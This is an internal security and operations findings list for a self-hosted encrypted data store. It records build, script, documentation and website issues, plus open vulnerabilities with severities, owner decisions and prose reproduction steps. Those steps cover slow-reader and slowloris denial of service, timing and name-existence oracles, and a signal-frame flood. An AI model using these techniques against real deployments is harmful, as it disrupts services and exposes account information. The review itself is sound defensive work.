- Severity: Low; traced by the reviewer
- Scope: Operations and build; relevance: Owner decision
- Where: pom.xml :52-61, :147, :568-578 (the `release` profile: `oss.sonatype.org`, nexus-staging-maven-plugin 1.7.0); RUNNING.md :92, :191, :1421-1424; accessories/release/ (a README only)
- What: (a) The profile deploys to OSSRH, which to the reviewer's knowledge was shut down on 2025-06-30 for the Central Portal (not checked online). (b) No `project.build.outputTimestamp`, a floating base image and `apk upgrade`: neither the JARs nor the image can be built again bit for bit. (c) Nothing is signed: not the image archives, not Tolk's `SHA256SUMS`. (d) RUNNING.md says "A release attaches [sbom-gate.txt] to the SBOM files"; no release script exists. (e) The image is moved by `podman save` and `scp` without a checksum step. The website's download button needs this (R9-WEB-1). **2026-12-13 (REVIEW_CODEX.md, build reproducibility):** asks that the JDK, base image digest, scanner database date, source SHA and artifact digest are recorded together with the artifact, exceptions rechecked when an input changes, and reports kept for both Stone distributions. Not checked by us.
- Reproduction: Read in the files.
- To close it: `central-publishing-maven-plugin`, `outputTimestamp`, and a release script which records and signs the digests; decide what a 2.0 release consists of (JAR, image, Tolk binaries).

#### R10-OPS-1: `eds.sh start` always publishes host port 8443, also without HTTPS, and fails cryptically when it is taken

- Severity: Low; traced by the reviewer
- Scope: Operations and build; relevance: On hold (owner, 2026-12-13: waits for Tolk)
- Where: eds.sh :983-985
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (TOLKOPS2). The neighbour of R9-OPS-1 (eds.sh speaks plain HTTP only).
- Reproduction: Read.
- Status (2026-12-13): reported by the Mistral review (TOLKOPS2, Low, reasoned), confirmed by us in the code (read): `eds.sh` :983-985 builds `-p "${BIND}:${PORT}:8080" -p "${BIND}:8443:8443"` unconditionally, so port 8443 of the host is published without HTTPS and a start fails with a cryptic message when it is taken; `stone` publishes it only with `EDS_TLS_CERT`. Not run. Part of the on-hold group R9-OPS-1 (eds.sh).
- To close it: Publish 8443 only when `EDS_TLS_CERT` is set.

#### R10-OPS-4: What the release must record about the deployed traffic path: the TLS endpoint, the proxy boundary, grants kept out of proxy logs, capacity measurements, recovery codes in support workflows, and the time mapping across a daylight-saving change

- Severity: Low; traced by the reviewer
- Scope: Operations and build; relevance: Owner decision (a release checklist)
- Where: eds-quarkus application.properties :87-91, :151-153, :65, :70; RUNNING.md :225-230, :345-350; TrustedProxies.java :149-220; DirectTimeBinding.java :27-48
- What: REVIEW_CODEX.md (2026-12-13, a release and security review at c6266d99; its recommendation is "hold security sign-off"; its priorities are its own release judgment, not the rating of this file): the named settings alone do not describe the deployed path. A checklist to fill in per deployment: which endpoint terminates TLS, the protected link to the backend, the canonical public host, who can reach management, the certificate check of the database link; the real proxy boundary of the chosen container network (distinct accounting identities for unrelated clients, only the configured proxy supplying the client identity; `TrustedProxies` reports failure when it cannot list the interfaces), request targets with grants kept out of the logs, traces and diagnostics of every layer; peak connections, heap, queue depth, rejected work and recovery time under mixed traffic at each supported pool size (R9-HTTP-2); a recovery code treated as a credential in exports and diagnostics; and, because the direct time binding rides on an unsupported-properties channel of the ORM (a warning at the H2 start), a gate which opens data written by the previous version across a daylight-saving change on both databases.
- Reproduction: Read.
- Status (2026-12-13): raised by REVIEW_CODEX.md ("Transport, identity and capacity", Low to Medium in its tone), not verified by us beyond the lines being there (`application.properties` :87-91 a named TLS 1.3 configuration and management on loopback; RUNNING.md :345-350 operation without listener certificates behind a proxy). Not a defect; a list of evidence a release needs, in an area the owner has not discussed (deployment: servers, certificates, TLS termination versus stone access).
- To close it: The owner decides which of these are release evidence for 2.0; most are RUNNING.md checklist lines.

#### R9-OPS-7: A claim which is sent while the stone is still starting is answered "Invalid credentials" with no word that sending it again helps; the health check says "ready" before the claim gate is set

- Severity: Info; traced by the reviewer
- Scope: Operations and build; relevance: Fix if cheap
- Where: accessories/podman/stone :1976-2010 (`masterkey load`; the hint for a 401 is printed only when no code was sent, :2008), :1614-1619; eds.sh (`masterkey load`); eds-cli/internal/commands/stones.go :171; eds-quarkus DatabaseHealthCheck.java :60-67; eds-testing TestStone.awaitReady :402, FitNesseSuiteIT.awaitReady :133; accessories/test/flow-gate.sh :224-228
- What: Since R9-AUTHZ-1 is fixed, nothing claims a stone until its start has set the gate. The scripts, Tolk and the test harnesses wait for "ready" and send their claim once; a claim which lands in the moment between "ready" and the banner of the claim code (the stone sets "ready" first, then loads its settings and, if configured, runs the sanity check at start, and only then sets the claim: milliseconds on a usual start, longer with a large database and the sanity check at start; the wait for the database is before "ready", not in the gap) is refused as a wrong code is. RUNNING.md says so; the scripts do not. Named by the review after the change (R4); no harness was seen to fail from it. With R2-HTTP-7 (readiness while the stone is locked).
- Reproduction: Not run.
- To close it: The scripts repeat a claim once after a short wait when the answer is "Invalid credentials" and the stone has just started, or say that it may be too early; or the readiness waits for the gate (with R2-HTTP-7).

#### R9-OPS-6: Small items of the scripts, the build and RUNNING.md

- Severity: Info; traced by the reviewer
- Scope: Operations and build; relevance: Fix if cheap
- Where: eds-quarkus/src/main/rune/META-INF/microprofile-config.properties (no `quarkus.quinoa.ci`); eds.sh :631, :1002-1004, :1310, :1412; accessories/podman/stone :95-97, :1814-1817, :1912; accessories/podman/container-store.sh :40; accessories/podman/Containerfile :34; RUNNING.md :22, :1215-1217, :1457-1458, :2233; pom.xml; .grype.yaml :20; eds-cli/vendor
- What: (a) Quinoa probably runs `npm install`, not `npm ci`, unless `CI=true`: a release build through `eds.sh` may then write the lock file anew and runs install scripts (from memory of Quinoa's defaults, not checked); the build tools (vite, typescript) are in no scan though they make the bundle which is shipped. (b) `eds.sh` does not pass `EDS_MASTERKEY_URL` from the environment into the container (the `stone` script does): a stone which is locked without a word; `EDS_MASTERKEY_NEXT_URL` is looked for in the environment only, not in `eds.env`. (c) `STONE_BIND=` set but empty gives `-p ":8080:8080"`, every interface (plausible). (d) Paths go unquoted into the systemd unit (a blank breaks it). (e) `head | base64` without pipefail or a check of the length where a MasterKey is made. (f) `container-store.sh clean` runs `podman system reset --force`, which relies on `CONTAINERS_STORAGE_CONF` to stay inside the project; on a remote client (macOS) that variable is not used (plausible, not tried; with OPS-2). (g) `prepareBuilder` never builds or pulls `eds-builder:local` anew, so `--podman` builds run on an ever older JDK image. (h) RUNNING.md: "Without a database it keeps everything in memory" is stale (the stone refuses to start); the usage line leaves out `masterkey generate --next`, `rotate` and `finish`; `eds.env` with `EDS_DB_PASSWORD` and the `pg_dump` file are written with no mode named. (i) Stale entries of the pom (`eds-rest` in dependencyManagement, `dependency-check-maven` configured and never run), `.grype.yaml` speaks of Quarkus 3.40.1.2 while the pom has 3.40.1.1. (j) `go build` with a vendor directory does not check it against `go.sum`, and nothing runs `go mod verify`.
- Reproduction: Read in the files; (a), (c) and (f) not confirmed.
- To close it: Each is a line or two.

#### R10-OPS-2: `masterkey finish` replaces the MasterKey file in two separate `mv` steps: an interrupt between them leaves the stone locked with no MasterKey file

- Severity: Info; traced by the reviewer
- Scope: Operations and build; relevance: On hold (owner, 2026-12-13: waits for Tolk)
- Where: eds.sh :1456-1460; accessories/podman/stone :2074-2076
- What: Reported by REVIEW_MISTRAL.md (2026-12-13, a fresh review of the whole code base at c6266d99, seven area reviewers, each with a fresh context) (TOLKOPS3).
- Reproduction: Read.
- Status (2026-12-13): reported by the Mistral review (TOLKOPS3, Info, reasoned), confirmed by us in the code (read): `eds.sh` :1456-1460 moves the old MasterKey file away and then the next one into place in two separate `mv` commands; an interrupt in between leaves no MasterKey file (the same two steps in `stone` :2074-2076 were not read).
- To close it: Stage, then one atomic rename; the old file kept under its own name meanwhile.

#### R9-DOC-1 / R6-BBOX-9 / R8-BBOX-7: The README promises more than the stone does: "sees only ciphertext", "every row is sealed", "the MasterKey source, removed after start", "scanned in every build"

- Severity: Medium; read in the code again by the coordinator
- Scope: Documents; relevance: Owner decision
- Where: README.md :10-11, :29-30, :33-34, :59-60, :86-89, :113-114, :138-140; accessories/design/README.md :15-16; DOD-LEVELS.md :68; eds-schema.sql; accessories/podman/stone :70, :685, :1237; SECURITY.md :42, :58-61, :550
- What: (a) "Whoever runs the server sees only ciphertext" and "a dump of its database holds nothing readable" (R6-BBOX-9, now with what the audit of 2026-12-10 read): the database holds in clear the names of accounts, Circles, files and folders outside chambers, display names, media types, sizes, times, who is in which room, the settings of a Member, who invited whom, the Sessions and failed logins, and the graph of replies of the entries; and the running stone holds the MasterKey and sees the content of a room while it handles a request. SECURITY.md says most of it; its own list (:550) still leaves out the account and display names, the settings of a Member, the inviter, the Session rows, the counters of failed logins, the reply graph and the exact sizes. (b) "every row is sealed against change" and "any alteration is detected": 10 of 18 tables carry a seal (settings, members, circles, trustees, keys, invitations, metadata, features, circle_features, entries); not `eds_data` and `eds_data_parts` (the content is authenticated, the row is not), `eds_sessions`, `eds_circle_storage` (set to zero it defeats the ceiling), `eds_status_keys` (a row put in reads the status), `eds_masterkey`, `eds_datatypes`, `eds_versions`; a deletion and an old row put back are not seen (R5-CRYPTO-1). (c) "they have the database, but not the MasterKey" and the diagram's "The MasterKey source, removed after start": nothing removes the source, and the default of the project's own `stone` script keeps it as a file on the host (`STONE_MASTERKEY=file`); RUNNING.md :1081 says it with its condition, the README without. With the default setup the System Administrator has both. (d) "an SBOM that is scanned for vulnerabilities in every build": the scan needs `--sbom` or `-Psbom`; "the build fails if the code differs from [openapi.json]": it is a unit test, so not in a build without tests; the findings of the Go standard library are recorded, not failing (OPS-5). (e) **Found again by REVIEW_CODEX.md (2026-12-13, release and security review at c6266d99, recommendation "hold security sign-off"; its priority is its own release judgment, High):** the confidentiality promise is not one promise inside the documents either. SECURITY.md :35 and :42 and the table at :72 say that a dump of the database with the MasterKey as well does not reach a Circle, while :446 (the copy of the private keys in a Session is sealed by the MasterKey) and :657 (a download token, with the MasterKey and a database copy made while its Session lived, opens that object until a rotation of the Circle Secret) and :694 ("A holder of the MasterKey and the database" is out of scope) say the opposite for what a snapshot holds of live Sessions and grants. Checked by us: the lines say what the review quotes (read 2026-12-13); whether a Session copy plus the MasterKey opens more than the one object is not checked by us. The review asks for a table of every stored capability (long-lived keys, Sessions, grants, recovery, pending invitations, retiring versions: the secret needed, persistence, the event that invalidates it, what survives in a backup) and proposes wording for the README ("encrypts ordinary Circle content at rest and processes plaintext during authorized requests; keep database backups and MasterKey material under separate control; no general guarantee if both are compromised; chamber content has its own end-to-end model"). The README sentence of :11 is the one of (a). (f) The README (:33-34) says "any alteration is detected" where SECURITY.md (:624-628, :658) accepts deletion, replay and a restored older database: the review (Codex, item 5) asks to narrow the statement, to say how an operator would notice loss or rollback, and, if the release needs rollback detection, a trusted checkpoint outside the database; that is (b) above and R5-CRYPTO-1 (accepted by the owner 2026-12-07). Checked by us: both statements are in the files as quoted.
- Reproduction: Read in the documents and the schema.
- To close it: State the promise with its bounds in the README (content at rest; in a chamber also in use; what stays readable) and point to SECURITY.md; complete the list of :550; say where the MasterKey source lies by default and what that means; make :35, :42 and :72 of SECURITY.md say what :446, :657 and :694 say (or write the table of stored capabilities the review asks for); narrow "any alteration is detected" to what the seals cover. The owner decides the wording (open decision: the README's promise).

#### R10-DOC-1: The documents must suffice to rebuild the stone (owner, 2026-12-12): the design documents still name findings and tickets (SECURITY.md about 60 ids, PLAN.md about 19), and no check proves the goal

- Severity: Low; traced by the reviewer
- Scope: Documents; relevance: Fix if cheap
- Where: SECURITY.md (the tables of limits and accepted risks, :131-:707), PLAN.md; REQUIREMENTS.md :425 (no document refers to a ticket)
- What: Corrected 2026-12-12, each checked against the code: the sanity job (hourly; 180 days is the age before an object is checked again), the Guest level (there is none; `Not Applicable` is never written), the credential limit (1024 bytes decoded, not characters). Left: the ids of findings in the design documents, which the rule (no tickets in the design documents) forbids, and which tie the accepted limits to their rows. The comment in `eds-schema.sql` which said "For Guests" is corrected (a comment only; the fingerprint, schema manager and script tests pass).
- Reproduction: Read at HEAD 2026-12-12.
- To close it: Owner, 2026-12-12: when the current list of findings is cleared, the rule is enforced (no ids of findings or tickets in the design documents; tickets come from bugs and feature requests only). Then say each accepted limit in words where it stands and move the id to FINDINGS.md; then the check: a reviewer who has only the documents describes the stone and the differences from the code become rows.

#### R9-DOC-2: Sentences of the design documents which the code contradicts, and status lines which say "done" of the clients

- Severity: Low; traced by the reviewer
- Scope: Documents; relevance: Fix if cheap (the TOLK.md part is closed by T0; open: SECURITY.md, PASSPHRASE.md, RUNE.md, README)
- Where: accessories/design/SECURITY.md :92, :173, :284, :301, :308, :337, :465, :497, :499, :542, :555, :556, :606; PASSPHRASE.md :5; TOLK.md :5-7, :40; RUNE.md :5-9, :78-83; README.md :128-134; accessories/podman/Containerfile :63-65
- What: **2026-12-13 (REVIEW_CODEX.md, item 4, checked by us):** the README (:28-32) says the Stone Administrator is "the account that claimed a fresh stone, and every account with the ADMIN member role"; SECURITY.md (:24-31) reserves the name for the claimant and calls the role ADMIN an "administrator" (ACCESS-1); the code checks a sealed mark (`AbstractManager.requireStoneAdministrator` :1825-1829, used by SettingManager and ProcessDataTypeManager). The README is the one which is wrong; Mistral AUTH3 (R10-AUTH-3) found three more places in the code texts. SECURITY.md: :308 calls trusted proxies "a 2.1 candidate", they are built (`SourceFilter`); :92 "Each administrator may raise" the passphrase floor, only the Stone Administrator can; :542 says the listing of Circles is not stopped by a failing row and :499 the opposite (the code stops it); :555 "Look-alike letters are different names" is false for accounts and Circles (the unique `name_skeleton`); :497 "the one place which reads a name without the row", there are more (TrusteeEntity :98-116); :465 "270 characters" per origin can not be reached under the cap of 256; :606 lists as open what :560-576 mark accepted; :556 "opens one object until the Session ends", the code ends it after 60 minutes at the latest (stricter); :284 and :301: the body pools are sized when the stone starts, not when the setting changes, and a body is copied once, so the heap holds at least twice the count; :337 `EDS_DB_POOL_SIZE` is not strictly "the one source of both"; the management port, which the image opens on 0.0.0.0 (`EXPOSE 9000`), is not named among the safe defaults. PASSPHRASE.md :5 "Status: planned 2026-12-01, nothing built", while the 15 characters and 64 bits are the default of the code. TOLK.md :40 "Keys stay server-side: Tolk needs no crypto for EDS's data" against `eds-cli/internal/e2e`. RUNE.md :5 "done as far as described here" and TOLK.md :5 "done" against their own lists of what was never tried and against what they are: early proofs of concept (owner, 2026-12-10; R9-TOLK-9), and TOLK.md describes rooms and their administration, chambers, chat, features and calls, none of which is among the three tasks of Tolk. README.md "Status" names testing and the findings and not that the work on the clients starts now.
- Reproduction: Read in the documents and the code by the reviewer.
- Step done (ticket T0, 2026-12-11): the `TOLK.md` part is closed: its status line says what is built, what was tried and what is open, and the file has a binding part of the three tasks with "Not in Tolk" on top of the old text. Still open: SECURITY.md, PASSPHRASE.md, RUNE.md (status line) and the README.
- To close it: A pass over SECURITY.md with this list; a status line in RUNE.md, TOLK.md and the README which says what is built, what was tried and what is open.

#### R9-WEB-1: The website is the page for the day EDS 2.0 is final: what must be true on that day for it to speak the truth

- Severity: Info; read in the code again by the coordinator
- Scope: The website; relevance: For the launch of 2.0
- Where: eds-website/index.html :39-42, :84-86, :99-102, :127, :139; eds/pom.xml :8 (`2.0-SNAPSHOT`); `git tag` (the newest is `release_1.2.0`); eds/README.md :128-134
- What: (a) The button "Download Stone 2.x" and "Release notes and artifacts are on GitHub" lead to the releases page; the tree is 2.0-SNAPSHOT, the newest tag is release_1.2.0 of 2020, and the README says "The final 1.2 can be downloaded from haugr.net" where the site offers no 1.2 (what the releases page of GitHub holds was not looked up). (b) "Kept by Stone. Read through Rune. Scripted with Tolk." and three cards of the same weight show three products which are there. The stone is complete in its features and in testing; Rune and Tolk came into git on 2026-11-23, are not on the default branch the site links to (`master` has neither), were tried by scripts in headless Chromium and on Linux only, and the work on them starts now. (c) "Raise your own hill" leads to the README of `master`, which describes neither client. (d) Rune: "Just open a browser" (a new production stone can not be claimed from Rune, R9-RUNE-8; no phone, Firefox or Safari has seen it), "Share files, chat, plan and more" in the present tense (calls never ran with a real microphone or camera, reminders are for calls only and miss most of them, R9-RUNE-3). (e) Done in eds-website 3d29a7b (2026-12-10): Tolk's card says "Watches over your stones from your terminal" and names its three tasks.
- Reproduction: Read in both repositories.
- Owner (2026-12-10): The site is the new page for when EDS 2.0 is finalised, so that nothing it offers exists yet is expected; items (a) to (c) are a list for the launch, not faults. Its wording matters, so (d) and (e) are to be weighed. Tolk has three tasks (files, monitoring, configuring: R9-TOLK-9), which fits "The warden" and "Built for automation and monitoring"; what does not fit is "Watches over Rune and Stone": Tolk watches stones, nothing in it or planned for it watches Rune.
- To close it: At the launch: a 2.x release behind the button (R9-OPS-5), Rune and Tolk on the branch the links lead to, Rune able to make the first account or a word on the first step (R9-RUNE-8), and Rune's list of what it does true on that day.

#### R9-WEB-3: Small items of the website

- Severity: Info; read in the code again by the coordinator
- Scope: The website; relevance: Fix if cheap
- Where: eds-website/index.html (the `og:` tags); og-image.png; og-card.html; 404.html :14; robots.txt
- What: Left after eds-website 3d29a7b (2026-12-10), which took the IDE files out of git, gave `og-card.html` a `noindex` and the fonts of the site, and corrected humans.txt and the label of the x.com link: (a) `og-image.png` is 1.0 MB; no `og:image:width`, `height`, `alt`, `og:site_name` or canonical link. (b) An inline `style=` in 404.html and the `<style>` of og-card.html would break under a `style-src 'self'` policy. (c) `robots.txt` disallows `/cgi-bin/` only. (d) `/downloads/publickey.asc` is served by https://haugr.net (checked on 2026-12-10) and is kept out of git on purpose: a deployment of the site from the repository must keep the `downloads/` directory. Not faults: "CryptoShare" and CWS are both earlier names of EDS (owner). True as written: Apache 2.0, no telemetry and no account, no trackers and no CDN, copyright 2016 to 2026.
- Reproduction: Read in the repository.
- To close it: Each is a file or a line.

### Carried over, open or partly fixed

#### AUTH-8: Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations

- Severity: Medium
- Status: Partly (b4007a18); rest: see details
- Relevance: Accept
- Where: AbstractManager.spendThePassphraseCost, CommonDao.findMemberOfHighestPasswordCost
- Reproduction: With eds.crypto.pbe.iterations raised to 5,000,000 an unknown name took 4.5 s and an older account 0.19 s.
- To close it: Re-derive with the current count on a successful login (upgrade the account)

#### R2-HTTP-2: Slow-reading downloads still lock every other download out of the stone (AVAIL-1 fix bypassable)

- Severity: Medium
- Status: Partly (974b6000); rest: HTTP4-4 (Accepted, Q15)
- Relevance: Accept
- Where: eds-core/.../stream/ContentStreamer.java, WriteDeadline.java, StreamLimit.java
- Reproduction: Three Members open 6+6+4 downloads of a large object and read 128 KiB every 5 s: all 16 stone places stay taken and any new download gets 503.
- To close it: Minimum throughput per download and a total deadline, places per source as well as per Member.
- Owner decision: stream pace floor 32 KiB/s and fair shares best effort (the owner backlog)

#### HTTP3-2: Three Members keep every stream place with downloads they never read, renewed each minute

- Severity: Medium
- Status: Partly (3e24b752); rest: HTTP4-4 (Accepted, Q15)
- Relevance: Accept
- Where: eds-core/.../stream/StreamLimit.java, ContentStreamer.java, RateFloor.java; DataService.java
- Reproduction: Three Members open 6+6+4 downloads of a large object without reading, close and re-ask every 58 s; the Stone Administrator gets 503 on every download.
- To close it: Count places per source and Member with history, a short first-byte grace, and a queue for freed places
- Owner decision: fair shares of stream places are best effort (many accounts and addresses still win)

#### HTTP4-2 / NEW-8 / R5-BBOX-5 / R6-HTTP-3 / R6-BBOX-2: Behind a proxy which isn't trusted (the new default), one client kept the 32 body places of all clients with ~3 one-byte bodies a second: fixed by byte shares in place of the count; left: one who really sends the share (0.4 to 3.4 Mbit/s by heap)

- Severity: Medium
- Status: Partly (the byte shares of this increment); rest: a client who really sends a share keeps the group's bodies of that pool refused behind an untrusted proxy (trusted-proxy mechanism, 2.1; re-rated to Medium by the owner on 2026-12-06 and accepted as a limit)
- Relevance: Accept
- Where: BodyGate.java (`take`, `give`, `share`); BodyReceiver.java (`Pending.handle`, `release`); SourceFilter/TrustedProxies; stone Caddy template
- Reproduction: Through a streaming proxy keep 32 login bodies of Content-Length 100 open with one byte each, each replaced by a new one every 10 s: the other clients' bodies get 503.
- To close it: done: byte shares in place of the count, Caddy example buffers non-upload bodies, the shared share is in the docs. What is left closes only with the trusted-proxy mechanism (2.1 candidate, AVAIL-2R)
- Owner decision: trusted-proxy default (none now) or a precise mechanism (the owner backlog)

#### AVAIL-4 / R6-HTTP-9 / R8-HTTP-8: No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely

- Severity: Low
- Status: Partly (703ce1c1, 996f91e0); rest: BLACKBOX4-9
- Relevance: Accept
- Where: eds-quarkus/src/main/resources/application.properties (idle/read timeouts; no connection cap, no header deadline)
- Reproduction: Open connections and send an incomplete request head a byte at a time; a head trickled a byte every 50 s was still open after 152 s.
- To close it: A header-read deadline (not possible with current Vert.x) or make the proxy templates' header timeouts and a per-address connection cap a documented requirement
- Owner decision: header read deadline not possible with current Vert.x (mitigated in proxy templates): accept?

#### INPUT-4 / R6-AUTHZ-8: Circle names are an existence oracle across the stone

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: eds-core/.../managers/ProcessCircleManager.java (name conflict on create and rename)
- Reproduction: POST /circles or PUT /circles/{id} with a guessed name tells whether a Circle of that name exists anywhere on the stone.
- To close it: Scope uniqueness to the creator, or accept it as documented; rate-limit both operations
- Owner decision: accept stone-wide unique Circle names (existence oracle)? (report: or accept the documented open item)

#### R2-HTTP-7 / R5-BBOX-2 / R6-BBOX-3: Readiness says 'EDS is ready' while the stone is locked

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: eds-core/.../EDSHealthCheck.java (settings.isReady only); RUNNING.md readiness
- Reproduction: Start a stone with accounts and no MasterKey source; GET /q/health on the management port answers UP 'EDS is ready' while requests answer 'EDS is locked'.
- To close it: Report DOWN (or a separate locked check) while the MasterKey is not loaded.
- Owner decision: readiness (health) while the stone is locked: report not ready?
- 2026-12-10: and "ready" comes before the claim gate is set: R9-OPS-7

#### R5-AUTHZ-4 / R6-AUTHZ-3 / R8-DATA-3: A pending invitation into a Circle is deleted silently when the Circle Secret rotates; the invitee's acceptance succeeds without the Circle

- Severity: Low
- Status: Open; parked: owner question
- Relevance: Owner decision
- Where: RotationManager (start of a rotation, log "N pending invitations into it were deleted"); ProcessMemberManager.processInvitation (~:700, `grant.getKey().getStatus() != ACTIVE` -> delete)
- Reproduction: PoC authz/t16.py: alice invites `latecomer` into Fam, then rotateCircle; latecomer accepts: 200 "successfully processed", recovery code issued, login works, `fetchCircles` is empty.
- To close it: Tell the acceptor in the answer that the access to the Circle ended with a rotation and to ask the administrator again, and mark the invited account for the inviter (the token is not known at the rotation, so the grants cannot be re-wrapped).

#### R5-CRYPTO-6: A sealed value or seal of a MasterKey version which the database names but the stone lacks locks the whole stone, and a database writer can trigger it

- Severity: Low
- Status: Open
- Relevance: Accept
- Where: jce/MasterKey.java:805-838 (`lacksNewer`/`unavailable`: a stored value of a known newer version with no next secret in memory calls `keys().set(null)`); RowSeal.verify (:247-260, a seal "1.3.x"); MasterKeyManager.refreshVersions
- Reproduction: Would be confirmed by inserting an `eds_masterkey` row of version 3 in state NEXT and putting `AQAD...` into a Member's `salt`, then logging in. Also a restore of a database taken in the middle of a replacement into a stone which lacks the next source.
- To close it: Accept, or lock only after the same bad version is seen in rows of several tables; log once.

#### R5-HTTP-9: The default minimum pace of 32 KiB/s ends downloads and uploads of clients on slow links, and the message does not say which setting to change

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: Settings `eds.stream.min.bytes.per.second` (32768), `eds.stream.write.timeout.seconds` (60, also the grace), RateFloor, BodyReceiver (10 s grace for every JSON body)
- Reproduction: PoC http/: a 1 KiB/s reader is cut after about 50 s. A JSON body (login, addData with inline data up to 10 MiB) must keep 32 KiB/s after 10 s, so an inline upload of 10 MiB from a link under 256 kbit/s fails with 408.
- To close it: Name the setting in the 408 text and in the client-visible message of a cut upload; consider a default of 8 KiB/s.
- Owner decision: Default pace floor for slow links (R5-HTTP-9); recommendation: name the setting in the message now, decide the number with the limits topic.

#### R5-HTTP-11 / R6-HTTP-6 / R7-HTTP-1 / R7-FEAT-3 / R8-HTTP-4: The WebSocket accepts any `Origin`, has no limit of connections per Member after AUTH, and its read frames (GET, LIST, COUNT, JOIN) are not budgeted

- Severity: Low
- Status: Open
- Relevance: Accept
- Where: SocketEndpoint (no origin check); SocketHub.spend (only ADD, CHANGE, REMOVE, CLOSE); SocketWorkProducer (frames run on the shared Quarkus worker pool); SessionConnection
- Reproduction: Would be confirmed by 100 connections of one session each sending LIST frames in a loop and measuring the latency of `/circles` (not run).
- To close it: A per-Member connection limit and a token bucket for read frames; check `Origin` against the CORS setting plus the stone's own host.
- 2026-12-10: the connections per Member and the unsent budget are fixed (R9-HTTP-5); what remains is R10-HTTP-1; the reviewer found the missing Origin check sound (the token comes in the AUTH frame, no cookies)

#### R5-FEAT-6 / R6-FEAT-6: Signal frames have no frame-rate limit: an empty signal is free, and each signal is authenticated against the database before the interval is looked at

- Severity: Low
- Status: Open
- Relevance: Accept
- Where: SocketHub.signal (~1087-1105) and Budget (`signals.take(signal.length())`, take(0) always passes); features.signal -> FeatureManager.signal (verifyRequest and a Trustee read for every frame)
- Reproduction: PoC features/ws/Ws.java flood: 3000 empty SIGNAL frames to `calls` in 0.13 s were all handled and delivered (roughly 600 to 1000 a second for one connection, each with a database read).
- To close it: Spend one unit of a frame budget (like ENTRY_BURST) before the database check, and let a signal cost at least 1 even when empty.

#### R6-FEAT-7: Edits, closes and removals of entries are invisible to a client which was offline: no new position, no "changed after"

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: FeatureManager.java :462-501 (`changeEntry` keeps the position, sets only `changed`), :548-580 (`closeEntry` sets neither), :512-534 (removal); FeatureDao.java :172-232 (only `position` filters, no `changed`, no tombstone); FEATURES.md :137-138 (count / after mean "unread")
- Reproduction: Would be confirmed by: a client syncs `after=P`; meanwhile a message is edited, another removed and a plan closed; `list?after=P` and `count?after=P` show none of them. Not run.
- To close it: Give a change and a close a new position (as `replace()` does), or document "relist after a gap".

#### R8-FEAT-5: `keep: member` and `member-about` let a Member replace their entry whatever the kind says about change and remove

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: FeatureManager.java :411-419 (`addEntry`) and :857-879 (`replace`: checks `refuseClosed(own)` only, never `kind.change()` or `kind.remove()`)
- Reproduction: `features/t14.py`: kind `vote` with `keep: member, change: [], remove: []`: `PUT` of the entry answers 405 "Nobody may change", `DELETE` 405 "Nobody may remove", but `POST` of a new `vote` with another content answers 200 "replaced" (same entry id, content now "no"). A kind declared immutable is mutable by its author; a client which relies on the declaration for a vote or a receipt is misled.
- To close it: In the replace path require that `change` allows the author (or refuse the replace and say that `keep: member` implies that the author may change), and let `FeatureDeclaration` refuse `member` and `member-about` kinds which declare `change: []`.
- 2026-12-10: see R9-FEAT-4 (a)

#### REV3-10: `@SuppressWarnings` remains in main code and tests, against the owner rule of none: 80 annotation lines (25 main, 55 test; 85 keys of rule and site) of 116 (36 removed, counted again in the source after the review of 2026-12-09; the commit message of inc26 says 39 of 119 and is off by one or two), each named with its reason in `eds-core/src/test/resources/allowed-suppressions.txt` (59 lines); `NoSuppressionsTest` fails on a new one and on a stale entry and pins the Sonar exclusions in the poms

- Severity: Low
- Status: Partly (inc26, 2026-12-08: 38 of 118 markers removed, a ratchet test; the Sonar scan of 2026-12-09 reported no new violation in it); rest: `java:S3437` x16 and `java:S4926` (the Serializable decision), `java:S2925` x8 (Awaitility), the others each with a written reason
- Relevance: Fix if cheap
- Where: `eds-core/src/test/resources/allowed-suppressions.txt` (the list), `NoSuppressionsTest`; main: eds-api (`java:S3437` x16, `java:S4926`), EncryptedDataStore, SchemaManager.java, MasterKey.java (`awaitFetch`, `URLCONNECTION_SSRF_FD`), HybridKem, ProcessTrusteeManager, UploadDataManager, BodyCounter
- To close it: the decision on the Serializable classes of eds-api (16 + 1), a way to write the 8 waits of the tests without `java:S2925`; a suppression is added only with the owner's approval and written in `allowed-suppressions.txt` (the line for ITERATIONS.md is still to be written).

#### R4-3: The stone starts on a version 4 database whose id columns are still INTEGER (made before DATA-5): the start compares the version number only; the failure is visible (an error on the first id above 2^31), nothing is corrupted (REVIEW.md 9.3)

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: SchemaMigrations.java :52 (a found version equal to the current one is accepted); SchemaManager.java :278-281
- To close it: Accept; or inspect the id column types at the start and refuse a database whose ids are INTEGER (a few lines, H2 and PostgreSQL catalog queries).

#### R4-4: During a mixed restart a stone from before DATA-5 (two-int advisory lock form, `objsubid = 2`) and one after it (bigint form, `objsubid = 1`) take different PostgreSQL lock spaces, so both can run the same claim (rotation, sanity check, MasterKey job) for a moment: duplicated work, not corruption (REVIEW.md 9.3)

- Severity: Low
- Status: Open
- Relevance: Owner decision
- Where: PostgresClaims.java (`pg_try_advisory_lock(?, ?)` with `objsubid = 2` replaced by `pg_try_advisory_lock(?)` with `objsubid = 1` in 89f1862a)
- To close it: Accept; or write it into the release notes for any later change of the lock form.

#### TEST-2: Two tests carry a wall-clock bound which a loaded machine breaks: the flood test of the peers channel (10 000 ms for 100,000 pieces; 10146 ms at load 49, 15839 ms at load 66) and the 4500 ms bound of the slow readers test

- Severity: Low
- Status: Open
- Relevance: Fix if cheap
- Where: eds-core `PeersTest.testAFloodOfPiecesOfInventedSendersDoesNotStallTheChannelOrFillMemory` (a bound of 10 000 ms for 100,000 pieces: it failed once at a machine load of about 49 with 10146 ms and once at about 66 with 15839 ms, and passed alone and in the next runs; the bound is older than the run); eds-quarkus `EdsSlowReaderTest.testSlowReadersDoNotStarveTheStone` (4500 ms, kept below the 5 s acquisition timeout, which is its point; it took 5500 ms at a load of 30 to 77 in a run where a place was leaked on purpose)
